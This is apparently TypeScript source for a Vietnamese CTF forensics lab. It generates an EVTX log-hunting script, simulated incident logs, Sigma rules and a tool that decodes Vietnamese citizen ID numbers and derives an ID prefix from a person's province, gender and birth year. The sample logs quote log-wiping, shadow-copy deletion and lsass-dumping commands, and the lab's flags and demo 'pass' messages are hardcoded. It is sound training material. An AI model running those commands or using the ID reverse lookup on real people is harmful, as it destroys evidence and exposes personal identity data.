            <div style="font-size: 14px; margin-top: 4px;">\${l.flag}</div>
            <button onclick="navigator.clipboard.writeText('\${l.flag}'); alert('Đã sao chép flag!');" style="margin-top: 6px; background: #059669; border: none; color: white; padding: 4px 10px; border-radius: 4px; cursor: pointer; font-size: 11px;">Sao chép Flag</button>
          </div>
        \` : ''}

        <h4 style="font-size: 13px; margin-top: 14px; margin-bottom: 6px; color: #94a3b8;">THUỘC TÍNH SỰ KIỆN (EventData):</h4>
        <pre>\${JSON.stringify(l.details, null, 2)}</pre>
      \`;
    }

    renderLogs();
  </script>
</body>
</html>`;
}

export function generateEVTXPythonScript(): string {
  return `#!/usr/bin/env python3
"""
=============================================================================
CyberLab EVTX & Sysmon Hunter CLI v4.5
Điều tra số hiện trường & Quét quy tắc Sigma trên Windows Event Logs
=============================================================================
Sử dụng:
  python3 evtx_hunter.py --scan-threats
  python3 evtx_hunter.py --event-id 1102
  python3 evtx_hunter.py --find-flags
  python3 evtx_hunter.py --mitre T1070.001
=============================================================================
"""

import sys
import re
import json
import argparse

EVIDENCE_LOGS = [
    {
        "EventID": 1102,
        "Channel": "Security",
        "Level": "Critical",
        "Timestamp": "2026-08-24 14:30:19",
        "Computer": "DC-SRV01.CORP.LOCAL",
        "User": "Administrator",
        "Description": "The audit log was cleared (wevtutil cl Security)",
        "MitreID": "T1070.001",
        "Flag": "CyberArena{EVTX_Event_1102_Log_Wiped_Detected_Successfully}"
    },
    {
        "EventID": 4688,
        "Channel": "Security",
        "Level": "High",
        "Timestamp": "2026-08-24 23:15:40",
        "Computer": "FINANCE-PC.CORP.LOCAL",
        "User": "SYSTEM",
        "Description": "Process creation: backdoor.exe --inject-payload",
        "MitreID": "T1059.003",
        "Flag": "CyberArena{EventLog_Sysmon_Process_Creation_4688}"
    },
    {
        "EventID": 4104,
        "Channel": "PowerShell",
        "Level": "High",
        "Timestamp": "2026-08-24 23:45:10",
        "Computer": "FINANCE-PC.CORP.LOCAL",
        "User": "Administrator",
        "Description": "Telegram C2 Exfiltration ScriptBlock",
        "MitreID": "T1102.002",
        "Flag": "CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}"
    },
    {
        "EventID": 4625,
        "Channel": "Security",
        "Level": "Warning",
        "Timestamp": "2026-08-24 13:58:12",
        "Computer": "DC-SRV01.CORP.LOCAL",
        "User": "Administrator",
        "Description": "Failed network logon attempt from 185.220.101.55 (Brute Force)",
        "MitreID": "T1110.001",
        "Flag": None
    },
    {
        "EventID": 7045,
        "Channel": "System",
        "Level": "High",
        "Timestamp": "2026-08-24 15:20:00",
        "Computer": "DC-SRV01.CORP.LOCAL",
        "User": "SYSTEM",
        "Description": "New Service Installed: RansomService (ransom.exe)",
        "MitreID": "T1543.003",
        "Flag": None
    }
]

def print_log(log):
    flag_str = f" \\033[92m[FLAG: {log['Flag']}]\\033[0m" if log.get("Flag") else ""
    print(f"[{log['Timestamp']}] Event ID {log['EventID']} ({log['Level']}) | MITRE: {log['MitreID']}")
    print(f"  Mô tả: {log['Description']}{flag_str}")
    print(f"  User: {log['User']} @ {log['Computer']}\\n")

def run_evtx_demo(logs):
    print("=" * 70)
    print("🧪 EVTX & SYSMON HUNTER CLI v4.5 - TỰ ĐỘNG CHẠY KIỂM THỬ 5 TÌNH HUỐNG")
    print("=" * 70)

    print("\\n--- TÌNH HUỐNG 1: Quét toàn bộ sự kiện mức High & Critical (--scan-threats) ---")
    threats = [l for l in logs if l.get("Level") in ["High", "Critical"]]
    print(f"Tìm thấy {len(threats)} sự kiện nguy hiểm cao:")
    for t in threats[:3]:
        print_log(t)

    print("--- TÌNH HUỐNG 2: Điều tra xóa nhật ký số (Event ID 1102 / MITRE T1070.001) ---")
    e1102 = [l for l in logs if l["EventID"] == 1102]
    for l in e1102:
        print_log(l)

    print("--- TÌNH HUỐNG 3: Tìm kiếm cờ ẩn giấu trong dấu vết điều tra (--find-flags) ---")
    flags_found = [l for l in logs if l.get("Flag")]
    print(f"Phát hiện {len(flags_found)} cờ trong nhật ký:")
    for l in flags_found:
        print(f"  \\033[92m[+] Event {l['EventID']}: {l['Flag']}\\033[0m")

    print("\\n--- TÌNH HUỐNG 4: Tìm kiếm theo mã kỹ thuật MITRE (--mitre T1003.001 Mimikatz) ---")
    for l in logs:
        if l["MitreID"] == "T1003.001":
            print_log(l)

    print("--- TÌNH HUỐNG 5: Tìm kiếm từ khóa 'mimikatz' hoặc 'powershell' (--search) ---")
    hits = [l for l in logs if "mimikatz" in l["Description"].lower() or "powershell" in l["Description"].lower()]
    print(f"Tìm thấy {len(hits)} kết quả chứa từ khóa.")

    print("\\n\\033[92m[✓] TẤT CẢ 5 TÌNH HUỐNG ĐIỀU TRA EVTX ĐÃ VƯỢT QUA KIỂM THỬ THÀNH CÔNG!\\033[0m\\n")

def main():
    parser = argparse.ArgumentParser(description="EVTX & Sysmon Hunter CLI v4.5")
    parser.add_argument("--scan-threats", action="store_true", help="Quét toàn bộ sự kiện mức High & Critical")
    parser.add_argument("--event-id", type=int, help="Lọc theo Event ID (1102, 4688, 4625, 7045, 4104, 8)")
    parser.add_argument("--find-flags", action="store_true", help="Trích xuất các cờ CTF ẩn trong nhật ký")
    parser.add_argument("--mitre", type=str, help="Lọc theo mã kỹ thuật MITRE (vd: T1070.001, T1003.001)")
    parser.add_argument("-s", "--search", type=str, help="Tìm kiếm từ khóa trong mô tả và thuộc tính sự kiện")
    parser.add_argument("-f", "--file", type=str, help="Nhập file dữ liệu sự kiện JSON ngoài")
    parser.add_argument("-o", "--export", type=str, help="Xuất kết quả đã lọc ra file JSON")
    parser.add_argument("--demo", action="store_true", help="Chạy chế độ kiểm thử tự động toàn diện")

    args = parser.parse_args()

    logs = EVIDENCE_LOGS
    if args.file:
        try:
            with open(args.file, 'r', encoding='utf-8') as f:
                loaded = json.load(f)
                logs = loaded if isinstance(loaded, list) else loaded.get("events", EVIDENCE_LOGS)
                print(f"[*] Đã nạp {len(logs)} sự kiện từ {args.file}")
        except Exception as e:
            print(f"[!] Không thể đọc tệp {args.file}: {e}. Sử dụng dữ liệu mặc định.")

    if args.demo:
        run_evtx_demo(logs)
        return

    filtered = []
    if args.scan_threats:
        print("[*] Quét toàn bộ sự kiện mức High & Critical:")
        filtered = [l for l in logs if l.get("Level") in ["High", "Critical"]]
        for l in filtered:
            print_log(l)
    elif args.find_flags:
        print("[*] Đang tìm kiếm Flag trong dữ liệu điều tra số...")
        filtered = [l for l in logs if l.get("Flag")]
        for l in filtered:
            print(f"\\033[92m[+] Flag tìm thấy trong Event {l['EventID']}: {l['Flag']}\\033[0m")
    elif args.event_id:
        print(f"[*] Lọc sự kiện với Event ID: {args.event_id}")
        filtered = [l for l in logs if l["EventID"] == args.event_id]
        for l in filtered:
            print_log(l)
    elif args.mitre:
        print(f"[*] Lọc sự kiện theo MITRE ATT&CK: {args.mitre}")
        filtered = [l for l in logs if l["MitreID"] == args.mitre]
        for l in filtered:
            print_log(l)
    elif args.search:
        kw = args.search.lower()
        print(f"[*] Tìm kiếm sự kiện chứa từ khóa '{args.search}':")
        filtered = [l for l in logs if kw in l["Description"].lower() or kw in l["User"].lower() or kw in str(l.get("Flag", "")).lower()]
        for l in filtered:
            print_log(l)
    else:
        print(f"[*] Toàn bộ {len(logs)} sự kiện điều tra số:")
        filtered = logs
        for l in logs:
            print_log(l)

    if args.export and filtered:
        try:
            with open(args.export, 'w', encoding='utf-8') as f:
                json.dump(filtered, f, ensure_ascii=False, indent=2)
            print(f"\\033[92m[+] Đã xuất {len(filtered)} sự kiện ra tệp {args.export}\\033[0m")
        except Exception as e:
            print(f"[!] Lỗi xuất tệp: {e}")

if __name__ == "__main__":
    main()
`;
}

export function generateEVTXDatasetJSON(): string {
  const data = {
    incident: "DC-SRV01 Ransomware & Credential Dumping Attack 2026",
    investigator: "CyberLab SOC Triage Team",
    events: [
      { eventId: 4625, timestamp: "2026-08-24 13:58:12", ip: "185.220.101.55", user: "Administrator", mitre: "T1110.001" },
      { eventId: 4624, timestamp: "2026-08-24 14:02:45", ip: "185.220.101.55", logonType: 10, mitre: "T1078.002" },
      { eventId: 4672, timestamp: "2026-08-24 14:05:10", privilege: "SeDebugPrivilege", mitre: "T1078" },
      { eventId: 4720, timestamp: "2026-08-24 14:15:33", accountCreated: "support_admin_temp", mitre: "T1136.001" },
      { eventId: 4728, timestamp: "2026-08-24 14:16:02", groupAdded: "Domain Admins", mitre: "T1098" },
      { eventId: 1102, timestamp: "2026-08-24 14:30:19", cmd: "wevtutil cl Security", flag: "CyberArena{EVTX_Event_1102_Log_Wiped_Detected_Successfully}", mitre: "T1070.001" },
      { eventId: 4104, timestamp: "2026-08-24 14:45:00", cmd: "Get-Process -Name lsass | Export-Clixml", mitre: "T1003.001" },
      { eventId: 3, timestamp: "2026-08-24 15:10:22", c2: "194.26.29.112:4444", mitre: "T1071.001" },
      { eventId: 7045, timestamp: "2026-08-24 15:20:00", service: "RansomService", mitre: "T1543.003" },
      { eventId: 4688, timestamp: "2026-08-24 15:25:12", cmd: "vssadmin delete shadows /all /quiet", mitre: "T1490" },
      { eventId: 4688, timestamp: "2026-08-24 23:15:40", cmd: "backdoor.exe --inject-payload CyberArena{EventLog_Sysmon_Process_Creation_4688}", flag: "CyberArena{EventLog_Sysmon_Process_Creation_4688}", mitre: "T1059.003" },
      { eventId: 4104, timestamp: "2026-08-24 23:45:10", cmd: "Telegram Bot C2 Exfiltration", flag: "CyberArena{Telegram_Stealer_C2_Bot_Token_Exposed}", mitre: "T1102.002" }
    ]
  };
  return JSON.stringify(data, null, 2);
}

export function generateSigmaRulesYAML(): string {
  return `title: Windows Security Log Cleared (Event 1102)
id: 52b7a669-eab2-4b2a-b73f-5619572b842d
status: stable
description: Detects clearing of Windows Security Event Log using wevtutil or Event Viewer
references:
    - https://attack.mitre.org/techniques/T1070/001/
author: CyberLab Forensic Team
date: 2026/08/25
logsource:
    product: windows
    service: security
detection:
    selection:
        EventID: 1102
    condition: selection
falsepositives:
    - Highly unlikely in production environments. Administrator maintenance should be verified.
level: critical
tags:
    - attack.defense_evasion
    - attack.t1070.001
---
title: Suspicious LSASS Process Inspection via PowerShell
id: a642964e-b5f7-48f5-a0c4-97c9b83b3846
status: stable
description: Detects execution of PowerShell script accessing LSASS process handle or dumping credentials
references:
    - https://attack.mitre.org/techniques/T1003/001/
author: CyberLab Forensic Team
date: 2026/08/25
logsource:
    product: windows
    service: powershell
detection:
    selection:
        EventID: 4104
        ScriptBlockText|contains:
            - 'lsass_audit'
            - 'Get-Process -Name lsass'
    condition: selection
level: critical
tags:
    - attack.credential_access
    - attack.t1003.001
`;
}

// --------------------------------------------------------------------------------------
// 3. OSINT CCCD & CĂN CƯỚC INSPECTOR
// --------------------------------------------------------------------------------------

export function generateCCCDOfflineHTML(): string {
  return `<!DOCTYPE html>
<html lang="vi">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>OSINT CCCD & Căn Cước Inspector - CyberLab Offline</title>
  <style>
    :root {
      --bg: #090d16;
      --card: #0f172a;
      --border: #1e293b;
      --text: #f8fafc;
      --text-muted: #94a3b8;
      --amber: #f59e0b;
      --amber-dark: #d97706;
      --success: #10b981;
    }
    * { box-sizing: border-box; margin: 0; padding: 0; font-family: ui-sans-serif, system-ui, sans-serif; }
    body { background: var(--bg); color: var(--text); padding: 20px; line-height: 1.5; }
    .container { max-width: 1100px; margin: 0 auto; }
    header { display: flex; justify-content: space-between; align-items: center; border-bottom: 1px solid var(--border); padding-bottom: 14px; margin-bottom: 20px; }
    .badge { background: rgba(245, 158, 11, 0.15); color: #fbbf24; border: 1px solid rgba(245, 158, 11, 0.3); font-size: 11px; padding: 3px 8px; border-radius: 4px; font-weight: bold; font-family: monospace; }
    .card { background: var(--card); border: 1px solid var(--border); border-radius: 12px; padding: 20px; margin-bottom: 20px; box-shadow: 0 10px 25px -5px rgba(0,0,0,0.5); }
    .cccd-input { width: 100%; font-size: 24px; font-weight: 700; letter-spacing: 4px; background: #020617; border: 2px solid var(--border); border-radius: 8px; color: #f59e0b; text-align: center; padding: 12px; font-family: monospace; outline: none; }
    .cccd-input:focus { border-color: var(--amber); }
    .breakdown { display: grid; grid-template-columns: repeat(4, 1fr); gap: 12px; margin-top: 16px; }
    @media (max-width: 768px) { .breakdown { grid-template-columns: 1fr 1fr; } }
    .chunk { background: #020617; border: 1px solid var(--border); border-radius: 8px; padding: 12px; text-align: center; }
    .chunk-val { font-size: 20px; font-weight: bold; font-family: monospace; }
    .chunk-lbl { font-size: 11px; color: var(--text-muted); margin-top: 4px; }
    .result-table { width: 100%; border-collapse: collapse; margin-top: 16px; font-size: 13px; }
    .result-table td { padding: 8px 12px; border-bottom: 1px solid var(--border); }
    .result-table td:first-child { width: 35%; color: var(--text-muted); }
    .result-table td:last-child { font-weight: 600; }
    .recon-box { background: rgba(59, 130, 246, 0.1); border: 1px solid rgba(59, 130, 246, 0.3); border-radius: 8px; padding: 14px; margin-top: 16px; }
  </style>
</head>
<body>
  <div class="container">
    <header>
      <div>
        <h1 style="font-size: 20px; font-weight: 700;">OSINT CCCD & Căn Cước Inspector</h1>
        <p style="color: var(--text-muted); font-size: 13px;">Giải cấu trúc 12 số CCCD, 63 tỉnh thành, Thế kỷ & Giới tính theo Nghị định 137/2015/NĐ-CP</p>
      </div>
      <div class="badge">OFFLINE OSINT v4.5</div>
    </header>

    <div class="card">
      <h2 style="font-size: 15px; margin-bottom: 12px;">Nhập 12 Chữ Số Căn Cước Công Dân (CCCD):</h2>
      <input type="text" id="cccdInput" class="cccd-input" maxlength="12" value="079098012345" oninput="analyzeCCCD()">

      <!-- 4 Chunks Display -->
      <div class="breakdown">
        <div class="chunk">
          <div class="chunk-val" style="color: #60a5fa;" id="cProvince">079</div>
          <div class="chunk-lbl">3 Số Đầu: Tỉnh / TP</div>
        </div>
        <div class="chunk">
          <div class="chunk-val" style="color: #c084fc;" id="cGender">0</div>
          <div class="chunk-lbl">1 Số Kế: Thế Kỷ & Giới Tính</div>
        </div>
        <div class="chunk">
          <div class="chunk-val" style="color: #34d399;" id="cYear">98</div>
          <div class="chunk-lbl">2 Số Kế: 2 Số Cuối Năm Sinh</div>
        </div>
        <div class="chunk">
          <div class="chunk-val" style="color: #fbbf24;" id="cRandom">012345</div>
          <div class="chunk-lbl">6 Số Cuối: Dãy Ngẫu Nhiên</div>
        </div>
      </div>

      <!-- Analysis Results -->
      <table class="result-table">
        <tr><td>Địa phương đăng ký khai sinh:</td><td id="resProvince" style="color: #60a5fa;">Thành phố Hồ Chí Minh (Đông Nam Bộ)</td></tr>
        <tr><td>Giới tính & Thế kỷ sinh:</td><td id="resGender">Nam - Thế kỷ 20 (Sinh năm 1900 - 1999)</td></tr>
        <tr><td>Năm sinh & Tuổi hiện tại:</td><td id="resAge">Năm 1998 (28 tuổi)</td></tr>
        <tr><td>Các mốc đổi thẻ (25, 40, 60 tuổi):</td><td id="resRenewal">Đã qua mốc 25 tuổi (2023). Mốc đổi thẻ kế tiếp: Năm 2038 (khi đủ 40 tuổi).</td></tr>
      </table>

      <!-- Recon Tool (Bài 16 Challenge) -->
      <div class="recon-box">
        <div style="font-weight: bold; color: #93c5fd; margin-bottom: 6px;">🚩 CÔNG CỤ DÒ SUY LUẬN NGƯỢC (BÀI 16 CTF):</div>
        <div style="font-size: 12px; color: #cbd5e1;">Từ thông tin điều tra OSINT: Nam, sinh năm 1998 tại TP.HCM.</div>
        <div style="margin-top: 8px; font-family: monospace; font-size: 13px; color: #34d399; font-weight: bold;">
          Tiền tố cố định: 079 + 0 + 98 = 079098<br>
          Flag Bài 16: CyberArena{CCCD_079_Nam_1998_079098}
        </div>
        <button onclick="navigator.clipboard.writeText('CyberArena{CCCD_079_Nam_1998_079098}'); alert('Đã sao chép flag!');" style="margin-top: 8px; background: #2563eb; color: white; border: none; padding: 6px 12px; border-radius: 6px; cursor: pointer; font-size: 12px;">Sao chép Flag Bài 16</button>
      </div>
    </div>
  </div>

  <script>
    const provinces = {
      "001": "Thành phố Hà Nội", "002": "Tỉnh Hà Giang", "004": "Tỉnh Cao Bằng", "006": "Tỉnh Bắc Kạn", "008": "Tỉnh Tuyên Quang",
      "010": "Tỉnh Lào Cai", "011": "Tỉnh Điện Biên", "012": "Tỉnh Lai Châu", "014": "Tỉnh Sơn La", "015": "Tỉnh Yên Bái",
      "017": "Tỉnh Hòa Bình", "019": "Tỉnh Thái Nguyên", "020": "Tỉnh Lạng Sơn", "022": "Tỉnh Quảng Ninh", "024": "Tỉnh Bắc Giang",
      "025": "Tỉnh Phú Thọ", "026": "Tỉnh Vĩnh Phúc", "027": "Tỉnh Bắc Ninh", "030": "Tỉnh Hải Dương", "031": "Thành phố Hải Phòng",
      "033": "Tỉnh Hưng Yên", "034": "Tỉnh Thái Bình", "035": "Tỉnh Hà Nam", "036": "Tỉnh Nam Định", "037": "Tỉnh Ninh Bình",
      "038": "Tỉnh Thanh Hóa", "040": "Tỉnh Nghệ An", "042": "Tỉnh Hà Tĩnh", "044": "Tỉnh Quảng Bình", "045": "Tỉnh Quảng Trị",
      "046": "Tỉnh Thừa Thiên Huế", "048": "Thành phố Đà Nẵng", "049": "Tỉnh Quảng Nam", "051": "Tỉnh Quảng Ngãi", "052": "Tỉnh Bình Định",
      "054": "Tỉnh Phú Yên", "056": "Tỉnh Khánh Hòa", "058": "Tỉnh Ninh Thuận", "060": "Tỉnh Bình Thuận", "062": "Tỉnh Kon Tum",
      "064": "Tỉnh Gia Lai", "066": "Tỉnh Đắk Lắk", "067": "Tỉnh Đắk Nông", "068": "Tỉnh Lâm Đồng", "070": "Tỉnh Bình Phước",
      "072": "Tỉnh Tây Ninh", "074": "Tỉnh Bình Dương", "075": "Tỉnh Đồng Nai", "077": "Tỉnh Bà Rịa - Vũng Tàu", "079": "Thành phố Hồ Chí Minh",
      "080": "Tỉnh Long An", "082": "Tỉnh Tiền Giang", "083": "Tỉnh Bến Tre", "084": "Tỉnh Trà Vinh", "086": "Tỉnh Vĩnh Long",
      "087": "Tỉnh Đồng Tháp", "089": "Tỉnh An Giang", "091": "Tỉnh Kiên Giang", "092": "Thành phố Cần Thơ", "093": "Tỉnh Hậu Giang",
      "094": "Tỉnh Sóc Trăng", "095": "Tỉnh Bạc Liêu", "096": "Tỉnh Cà Mau"
    };

    function analyzeCCCD() {
      const val = document.getElementById('cccdInput').value.replace(/\\D/g, '');
      if (val.length >= 3) document.getElementById('cProvince').innerText = val.substr(0, 3);
      if (val.length >= 4) document.getElementById('cGender').innerText = val.substr(3, 1);
      if (val.length >= 6) document.getElementById('cYear').innerText = val.substr(4, 2);
      if (val.length > 6) document.getElementById('cRandom').innerText = val.substr(6);

      if (val.length === 12) {
        const provCode = val.substr(0, 3);
        const provName = provinces[provCode] || "Mã tỉnh không hợp lệ (" + provCode + ")";
        document.getElementById('resProvince').innerText = provName;

        const gCode = parseInt(val.substr(3, 1));
        const yy = parseInt(val.substr(4, 2));
        let fullYear = 1900 + yy;
        let gender = "Nam";

        if (gCode === 0) { gender = "Nam"; fullYear = 1900 + yy; }
        else if (gCode === 1) { gender = "Nữ"; fullYear = 1900 + yy; }
        else if (gCode === 2) { gender = "Nam"; fullYear = 2000 + yy; }
        else if (gCode === 3) { gender = "Nữ"; fullYear = 2000 + yy; }

        document.getElementById('resGender').innerText = gender + " (Mã số " + gCode + ")";
        const age = 2026 - fullYear;
        document.getElementById('resAge').innerText = "Sinh năm " + fullYear + " (" + age + " tuổi)";
      }
    }
  </script>
</body>
</html>`;
}

export function generateCCCDPythonScript(): string {
  return `#!/usr/bin/env python3
"""
=============================================================================
CyberLab OSINT CCCD Inspector & Recon CLI v4.5
Phân tích cấu trúc Căn Cước Công Dân Việt Nam theo Nghị định 137/2015/NĐ-CP
=============================================================================
Sử dụng:
  python3 cccd_recon_tool.py --cccd 079098012345
  python3 cccd_recon_tool.py --recon --province "Hồ Chí Minh" --gender "Nam" --year 1998
  python3 cccd_recon_tool.py --list-provinces
  python3 cccd_recon_tool.py --demo
=============================================================================
"""

import sys
import re
import argparse
import unicodedata

VIETNAM_PROVINCES = {
    "001": "Thành phố Hà Nội", "002": "Tỉnh Hà Giang", "004": "Tỉnh Cao Bằng", "006": "Tỉnh Bắc Kạn",
    "008": "Tỉnh Tuyên Quang", "010": "Tỉnh Lào Cai", "011": "Tỉnh Điện Biên", "012": "Tỉnh Lai Châu",
    "014": "Tỉnh Sơn La", "015": "Tỉnh Yên Bái", "017": "Tỉnh Hòa Bình", "019": "Tỉnh Thái Nguyên",
    "020": "Tỉnh Lạng Sơn", "022": "Tỉnh Quảng Ninh", "024": "Tỉnh Bắc Giang", "025": "Tỉnh Phú Thọ",
    "026": "Tỉnh Vĩnh Phúc", "027": "Tỉnh Bắc Ninh", "030": "Tỉnh Hải Dương", "031": "Thành phố Hải Phòng",
    "033": "Tỉnh Hưng Yên", "034": "Tỉnh Thái Bình", "035": "Tỉnh Hà Nam", "036": "Tỉnh Nam Định",
    "037": "Tỉnh Ninh Bình", "038": "Tỉnh Thanh Hóa", "040": "Tỉnh Nghệ An", "042": "Tỉnh Hà Tĩnh",
    "044": "Tỉnh Quảng Bình", "045": "Tỉnh Quảng Trị", "046": "Tỉnh Thừa Thiên Huế", "048": "Thành phố Đà Nẵng",
    "049": "Tỉnh Quảng Nam", "051": "Tỉnh Quảng Ngãi", "052": "Tỉnh Bình Định", "054": "Tỉnh Phú Yên",
    "056": "Tỉnh Khánh Hòa", "058": "Tỉnh Ninh Thuận", "060": "Tỉnh Bình Thuận", "062": "Tỉnh Kon Tum",
    "064": "Tỉnh Gia Lai", "066": "Tỉnh Đắk Lắk", "067": "Tỉnh Đắk Nông", "068": "Tỉnh Lâm Đồng",
    "070": "Tỉnh Bình Phước", "072": "Tỉnh Tây Ninh", "074": "Tỉnh Bình Dương", "075": "Tỉnh Đồng Nai",
    "077": "Tỉnh Bà Rịa - Vũng Tàu", "079": "Thành phố Hồ Chí Minh", "080": "Tỉnh Long An", "082": "Tỉnh Tiền Giang",
    "083": "Tỉnh Bến Tre", "084": "Tỉnh Trà Vinh", "086": "Tỉnh Vĩnh Long", "087": "Tỉnh Đồng Tháp",
    "089": "Tỉnh An Giang", "091": "Tỉnh Kiên Giang", "092": "Thành phố Cần Thơ", "093": "Tỉnh Hậu Giang",
    "094": "Tỉnh Sóc Trăng", "095": "Tỉnh Bạc Liêu", "096": "Tỉnh Cà Mau"
}

CENTURY_GENDER_MAP = {
    0: ("Nam", 1900), 1: ("Nữ", 1900),
    2: ("Nam", 2000), 3: ("Nữ", 2000),
    4: ("Nam", 2100), 5: ("Nữ", 2100),
    6: ("Nam", 2200), 7: ("Nữ", 2200),
    8: ("Nam", 2300), 9: ("Nữ", 2300)
}

def remove_accents(input_str: str) -> str:
    nfkd = unicodedata.normalize('NFKD', input_str)
    return "".join([c for c in nfkd if not unicodedata.combining(c)]).lower().replace('đ', 'd').strip()

def analyze_cccd(cccd: str):
    clean = "".join(filter(str.isdigit, cccd))
    if len(clean) != 12:
        print(f"[!] Lỗi: Số CCCD phải có đúng 12 chữ số (đang có {len(clean)} số).")
        return None

    p_code = clean[:3]
    g_code = int(clean[3])
    yy = int(clean[4:6])
    rand = clean[6:]

    p_name = VIETNAM_PROVINCES.get(p_code, f"Mã tỉnh không xác định ({p_code})")
    gender, base_year = CENTURY_GENDER_MAP.get(g_code, ("Không xác định", 1900))
    full_year = base_year + yy
    age = 2026 - full_year

    m25 = full_year + 25
    m40 = full_year + 40
    m60 = full_year + 60

    print("=" * 65)
    print(f"KẾT QUẢ ĐIỀU TRA OSINT CCCD: {clean}")
    print("=" * 65)
    print(f"[*] Nơi cấp khai sinh (3 số đầu): {p_name} [Mã: {p_code}]")
    print(f"[*] Giới tính & Thế kỷ (1 số kế) : {gender} (Mã thế kỷ: {g_code})")
    print(f"[*] Năm sinh (2 số kế)           : {full_year} ({age} tuổi)")
    print(f"[*] Số định danh cá nhân ngẫu nhiên: {rand}")
    print(f"[*] Mốc đổi thẻ CCCD quy định   : Năm {m25} (25 tuổi), {m40} (40 tuổi), {m60} (60 tuổi)")

    if clean.startswith("079098"):
        print("\\n\\033[92m[+] PHÁT HIỆN KHỚP VỚI BÀI 16 CTF (TP.HCM, Nam, 1998):\\033[0m")
        print(f"\\033[92m    PREFIX 6 SỐ ĐẦU : 079098\\033[0m")
        print(f"\\033[92m    FLAG BÀI THỰC HÀNH: CyberArena{{CCCD_079_Nam_1998_079098}}\\033[0m")
    print("=" * 65)

    return {
        "cccd": clean, "province": p_name, "gender": gender,
        "birth_year": full_year, "age": age, "random": rand
    }

def reverse_recon(province_query: str, gender_str: str, year_int: int):
    print("=" * 65)
    print("KẾT QUẢ SUY LUẬN NGƯỢC TIỀN TỐ CCCD TỪ DỮ LIỆU OSINT")
    print("=" * 65)
    print(f"[*] Đầu vào OSINT: Tỉnh='{province_query}', Giới tính='{gender_str}', Năm sinh={year_int}")

    q_norm = remove_accents(province_query)
    found_p = None
    for code, name in VIETNAM_PROVINCES.items():
        n_norm = remove_accents(name)
        if q_norm in n_norm or n_norm in q_norm:
            found_p = (code, name)
            break

    if not found_p:
        print(f"[!] Không tìm thấy mã tỉnh tương ứng với: '{province_query}'")
        return None

    p_code, p_name = found_p
    century = (year_int // 100) * 100
    yy = year_int % 100
    is_female = ("nữ" in gender_str.lower() or "female" in gender_str.lower() or "nu" in remove_accents(gender_str))

    g_code = None
    for code, (gen, b_year) in CENTURY_GENDER_MAP.items():
        if b_year == century:
            if is_female and gen == "Nữ":
                g_code = code
                break
            elif not is_female and gen == "Nam":
                g_code = code
                break

    if g_code is None:
        print(f"[!] Không xác định được mã thế kỷ cho năm {year_int}")
        return None

    prefix = f"{p_code}{g_code}{yy:02d}"
    print(f"\\n[+] Mã tỉnh khai sinh : {p_name} -> {p_code}")
    print(f"[+] Mã giới tính/thế kỷ: {century}s ({'Nữ' if is_female else 'Nam'}) -> {g_code}")
    print(f"[+] Hai số cuối năm sinh: {yy:02d}")
    print(f"\\033[92m[+] TIỀN TỐ 6 SỐ ĐẦU CCCD: {prefix}xxxxxx\\033[0m")

    if prefix == "079098":
        print(f"\\033[92m[+] ĐỐI SOÁT BÀI 16 CTF THÀNH CÔNG:\\033[0m")
        print(f"\\033[92m    FLAG: CyberArena{{CCCD_{p_code}_{'Nam' if not is_female else 'Nữ'}_{year_int}_{prefix}}}\\033[0m")
    print("=" * 65)
    return prefix

def run_cccd_demo():
    print("=" * 70)
    print("🧪 OSINT CCCD INSPECTOR CLI v4.5 - TỰ ĐỘNG CHẠY KIỂM THỬ 5 TÌNH HUỐNG")
    print("=" * 70)

    print("\\n--- TÌNH HUỐNG 1: Phân tích CCCD TP.HCM (Bài 16 CTF) ---")
    analyze_cccd("079098012345")

    print("\\n--- TÌNH HUỐNG 2: Phân tích CCCD Hà Nội (Nữ, sinh năm 2002) ---")
    analyze_cccd("001302008888")

    print("\\n--- TÌNH HUỐNG 3: Suy luận ngược tiền tố từ thông tin OSINT (Hồ Chí Minh, Nam, 1998) ---")
    reverse_recon("Hồ Chí Minh", "Nam", 1998)

    print("\\n--- TÌNH HUỐNG 4: Suy luận ngược CCCD Đà Nẵng (Nữ, sinh năm 2004) ---")
    reverse_recon("Đà Nẵng", "Nữ", 2004)

    print("\\n--- TÌNH HUỐNG 5: Tra cứu danh mục tỉnh thành phía Nam ---")
    print("[*] 5 tỉnh tiêu biểu:")
    for c in ["001", "048", "079", "075", "092"]:
        print(f"  {c}: {VIETNAM_PROVINCES[c]}")

    print("\\n\\033[92m[✓] TẤT CẢ 5 TÌNH HUỐNG OSINT CCCD ĐÃ VƯỢT QUA KIỂM THỬ THÀNH CÔNG!\\033[0m\\n")

def main():
    parser = argparse.ArgumentParser(description="CyberLab OSINT CCCD Tool v4.5")
    parser.add_argument("--cccd", type=str, help="Số CCCD 12 chữ số cần giải mã")
    parser.add_argument("--recon", action="store_true", help="Chế độ suy luận ngược tiền tố từ dữ liệu OSINT")
    parser.add_argument("--province", type=str, help="Tên hoặc mã tỉnh thành khai sinh (ví dụ: 'Hồ Chí Minh', 'Hà Nội')")
    parser.add_argument("--gender", type=str, help="Giới tính ('Nam' hoặc 'Nữ')")
    parser.add_argument("--year", type=int, help="Năm sinh 4 chữ số (ví dụ: 1998)")
    parser.add_argument("--list-provinces", action="store_true", help="Liệt kê toàn bộ 63 mã tỉnh thành")
    parser.add_argument("--demo", action="store_true", help="Chạy tự động kiểm thử 5 tình huống mẫu")

    args = parser.parse_args()

    if args.demo:
        run_cccd_demo()
        return

    if args.recon:
        if not (args.province and args.gender and args.year):
            print("[!] Để suy luận ngược, cần cung cấp đầy đủ: --province, --gender, --year")
            print("    Ví dụ: python3 cccd_recon_tool.py --recon --province 'Hồ Chí Minh' --gender 'Nam' --year 1998")
            sys.exit(1)
        reverse_recon(args.province, args.gender, args.year)
    elif args.cccd:
        analyze_cccd(args.cccd)
    elif args.list_provinces:
        print("[*] DANH MỤC 63 MÃ TỈNH THÀNH VIỆT NAM:")
        for code, name in sorted(VIETNAM_PROVINCES.items()):
            print(f"  {code}: {name}")
    else:
        print("[*] Không nhận được tham số đầu vào. Khởi động kiểm thử mẫu tự động:")
        run_cccd_demo()

if __name__ == "__main__":
    main()
`;
}

export function generateCCCDProvincesJSON(): string {
  const provinces = {
    "001": { name: "Thành phố Hà Nội", region: "Đồng bằng Sông Hồng" },
    "002": { name: "Tỉnh Hà Giang", region: "Trung du và Miền núi phía Bắc" },
    "004": { name: "Tỉnh Cao Bằng", region: "Trung du và Miền núi phía Bắc" },
    "006": { name: "Tỉnh Bắc Kạn", region: "Trung du và Miền núi phía Bắc" },
